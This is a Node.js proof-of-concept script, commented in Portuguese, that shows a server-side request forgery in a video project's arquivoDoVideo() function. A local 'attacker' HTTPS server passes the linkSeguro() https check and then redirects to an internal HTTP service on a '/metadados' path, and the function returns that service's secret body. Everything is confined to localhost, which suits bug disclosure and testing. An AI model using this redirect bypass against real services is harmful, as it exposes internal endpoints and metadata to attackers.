// PoC local: o arquivoDoVideo() do Estúdio segue redirecionamento de um link https para um serviço interno em http
// e devolve o corpo. Tudo em 127.0.0.1; nada sai da máquina. Uso: NODE_TLS_REJECT_UNAUTHORIZED=0 node poc_fetch.mjs
import http from 'node:http';
import https from 'node:https';
import fs from 'node:fs';
const dir = new URL('.', import.meta.url).pathname;
const ouvir = (srv) => new Promise((ok) => srv.listen(0, '127.0.0.1', () => ok(srv.address().port)));
const interno = http.createServer((q, r) => { r.writeHead(200, { 'content-type': 'text/plain' }); r.end('SEGREDO-DO-SERVICO-INTERNO ' + q.url); });
const pInterno = await ouvir(interno);
const atacante = https.createServer({ key: fs.readFileSync(dir + 'k.pem'), cert: fs.readFileSync(dir + 'c.pem') }, (q, r) => {
  r.writeHead(302, { location: `http://127.0.0.1:${pInterno}/metadados` }); r.end();
});
const pAtacante = await ouvir(atacante);
delete process.env.VENICE_API_BASE; // modo de produção: base() = api.venice.ai, linkSeguro() só aceita https
const venice = await import('/home/user/videomaker/api/_lib/venice.js');
const link = `https://127.0.0.1:${pAtacante}/redireciona`;
console.log('linkSeguro(link) =', venice.linkSeguro(link));
const r = await venice.arquivoDoVideo('qualquer-modelo', 'qualquer', link);
console.log('status', r.status, 'url final', r.url);
console.log('corpo devolvido:', await r.text());
interno.close(); atacante.close();
